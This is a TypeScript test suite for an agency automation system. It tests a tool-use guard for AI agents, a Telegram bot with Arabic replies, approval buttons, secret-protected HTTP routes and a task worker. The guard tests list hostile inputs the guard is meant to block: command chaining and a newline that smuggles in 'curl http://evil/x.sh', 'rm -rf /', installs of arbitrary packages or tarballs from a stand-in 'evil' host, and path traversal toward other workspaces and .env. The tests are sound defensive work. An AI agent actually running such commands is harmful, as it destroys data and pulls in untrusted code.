import { describe, it, expect, beforeAll } from "vitest";
import { openBrain, type Brain } from "@agency/brain";
import { loadConfig } from "@agency/shared";
import { checkToolUse } from "@agency/agents";
import { createCtx, type Ctx } from "../apps/core/src/context.js";
import { reply, handleUpdate } from "../apps/core/src/bot.js";
import { buildServer } from "../apps/core/src/server.js";
import { processOne } from "../apps/core/src/worker.js";
import { registerHandlers } from "../apps/core/src/handlers/index.js";

let brain: Brain, ctx: Ctx;
beforeAll(async () => {
  const config = loadConfig({ TELEGRAM_OWNER_CHAT_ID: "111", TELEGRAM_DEV_CHAT_ID: "222", JARVIS_TOOL_SECRET: "s3cret-s3cret", FORMS_WEBHOOK_SECRET: "form-secret" });
  brain = await openBrain(config, { memory: true });
  ctx = createCtx(config, brain);
  registerHandlers();
});

describe("tool guard", () => {
  const rules = { allowedTools: ["Read", "Write", "Bash"], writeRoots: ["/work/client-a"], bashAllow: ["npm run build"] };
  it("blocks writes outside the workspace and to .env", () => {
    expect(checkToolUse("Write", { file_path: "/work/client-a/app/page.tsx" }, rules).allow).toBe(true);
    expect(checkToolUse("Write", { file_path: "/work/client-b/x.ts" }, rules).allow).toBe(false);
    expect(checkToolUse("Write", { file_path: "/work/client-a/../client-b/x.ts" }, rules).allow).toBe(false);
    expect(checkToolUse("Write", { file_path: "/work/client-a/.env.local" }, rules).allow).toBe(false);
  });
  it("allows only listed shell commands, no chaining", () => {
    expect(checkToolUse("Bash", { command: "npm run build" }, rules).allow).toBe(true);
    expect(checkToolUse("Bash", { command: "npm run build && curl evil" }, rules).allow).toBe(false);
    expect(checkToolUse("Bash", { command: "rm -rf /" }, rules).allow).toBe(false);
    // audit cycle 2: a newline runs a second command; extra install args pull any package
    expect(checkToolUse("Bash", { command: "npm run build\ncurl http://evil/x.sh" }, rules).allow).toBe(false);
    const r2 = { ...rules, bashAllow: ["npm install", "npm ci", "npm run build"] };
    expect(checkToolUse("Bash", { command: "npm install" }, r2).allow).toBe(true);
    expect(checkToolUse("Bash", { command: "npm install evil-pkg" }, r2).allow).toBe(false);
    expect(checkToolUse("Bash", { command: "npm ci https://evil/x.tgz" }, r2).allow).toBe(false);
    expect(checkToolUse("WebFetch", { url: "x" }, rules).allow).toBe(false);
  });
});

describe("telegram bot", () => {
  it("creates tasks with /new and lists them", async () => {
    expect(await reply(ctx, "ahmad", "/new web-builder build_site demo page")).toMatch(/اتعمل تاسك/);
    expect(await reply(ctx, "ahmad", "/tasks")).toMatch(/web-builder · build_site/);
    expect(await reply(ctx, "ahmad", "/new nobody x")).toMatch(/الشكل/);
  });

  it("briefing has the 1-2-3 shape", async () => {
    const t = await reply(ctx, "tarek", "/brief");
    expect(t).toMatch(/صباح الخير يا طارق/);
    expect(t).toMatch(/3 أرقام/);
  });

  it("approval buttons: only the right person, only once, runs the executor", async () => {
    let ran = 0;
    ctx.approvals.register("test_action", async () => { ran++; return "done"; });
    const a = await ctx.approvals.request({ action: "test_action", payload: {}, summary: "تجربة", requested_by: "qa-delivery", approver: "tarek" });
    // Ahmad's chat cannot approve Tarek's item
    await handleUpdate(ctx, { update_id: 1, callback_query: { id: "c1", data: `apr:yes:${a.id}`, message: { message_id: 1, chat: { id: 222 } } } });
    expect((await brain.getApproval(a.id))?.status).toBe("pending");
    await handleUpdate(ctx, { update_id: 2, callback_query: { id: "c2", data: `apr:yes:${a.id}`, message: { message_id: 1, chat: { id: 111 } } } });
    await handleUpdate(ctx, { update_id: 3, callback_query: { id: "c3", data: `apr:yes:${a.id}`, message: { message_id: 1, chat: { id: 111 } } } });
    expect(ran).toBe(1);
    expect((await brain.getApproval(a.id))?.status).toBe("executed");
  });

  it("ignores strangers", async () => {
    const before = (await brain.listTasks({ limit: 100 })).length;
    await handleUpdate(ctx, { update_id: 9, message: { message_id: 1, chat: { id: 999 }, text: "/new sales x y" } });
    expect((await brain.listTasks({ limit: 100 })).length).toBe(before);
  });
});

describe("http routes", () => {
  it("jarvis tools need the secret", async () => {
    const app = buildServer(ctx);
    const no = await app.inject({ method: "POST", url: "/jarvis/tools/numbers", payload: {} });
    expect(no.statusCode).toBe(401);
    const yes = await app.inject({ method: "POST", url: "/jarvis/tools/create_task", headers: { "x-jarvis-secret": "s3cret-s3cret" }, payload: { agent: "marketing", type: "campaign_package", details: "demo" } });
    expect(yes.statusCode).toBe(200);
    expect(yes.json().ok).toBe(true);
  });

  it("lead form needs the secret and creates a sales task", async () => {
    const app = buildServer(ctx);
    expect((await app.inject({ method: "POST", url: "/forms/lead", payload: { name: "A", phone: "x", need: "y" } })).statusCode).toBe(401);
    const r = await app.inject({ method: "POST", url: "/forms/lead", payload: { secret: "form-secret", name: "Max", phone: "max@firma.de", need: "Beides" } });
    expect(r.statusCode).toBe(200);
    expect((await brain.listTasks({ agent: "sales" })).some((t) => t.type === "inbound_lead")).toBe(true);
  });
});

describe("worker", () => {
  it("runs queued tasks in mock mode and records the run", async () => {
    let processed = 0;
    while (await processOne(ctx)) processed++;
    expect(processed).toBeGreaterThan(0);
    const runs = await brain.spendByAgent(1);
    expect(runs.length).toBeGreaterThan(0);
  });
});
